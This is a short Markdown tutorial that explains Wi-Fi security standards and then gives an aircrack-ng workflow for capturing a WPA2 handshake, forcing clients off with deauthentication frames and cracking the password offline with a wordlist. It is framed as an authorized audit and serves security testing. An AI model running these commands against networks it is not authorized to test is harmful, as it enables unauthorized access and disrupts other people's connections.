# Wi-Fi Security & Aircrack-ng Basics

> [!IMPORTANT]
> Only audit wireless networks you own or have explicit written authorization to test.

---

## 1. Wireless Security Standards
- **WEP (Wired Equivalent Privacy)**: Completely broken due to short 24-bit RC4 Initialization Vectors (crackable in minutes). Never use.
- **WPA / WPA2-PSK (Pre-Shared Key)**: Uses a **4-Way Handshake** (EAPOL) to authenticate clients. Does not send the password over the air, but an attacker capturing the handshake (or PMKID) can run an **offline dictionary/brute-force attack**.
- **WPA2 / WPA3-Enterprise (802.1X)**: Uses a RADIUS server for per-user authentication (username/password or client certificates) — standard for corporate networks.
- **WPA3-Personal (SAE - Simultaneous Authentication of Equals)**: Replaces PSK with Dragonfly handshake, preventing offline dictionary attacks and providing forward secrecy.

---

## 2. Authorized Wireless Audit Workflow (`aircrack-ng`)
Requires a Wi-Fi adapter supporting **Monitor Mode** and **Packet Injection** (e.g., Alfa AWUS036ACH).
```bash
# 1. Kill interfering network processes & enable monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# 2. Scan nearby Access Points (BSSID, Channel, Encryption) and connected clients
sudo airodump-ng wlan0mon

# 3. Lock onto target AP channel & BSSID to capture the 4-way handshake
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w handshake wlan0mon

# 4. (Optional, authorized test) Send deauth frame to force client reconnection & handshake
sudo aireplay-ng -0 3 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon

# 5. Audit captured handshake strength offline
aircrack-ng -w /usr/share/wordlists/rockyou.txt handshake-01.cap
# Or convert to .hc22000 for GPU cracking with Hashcat (-m 22000)
```
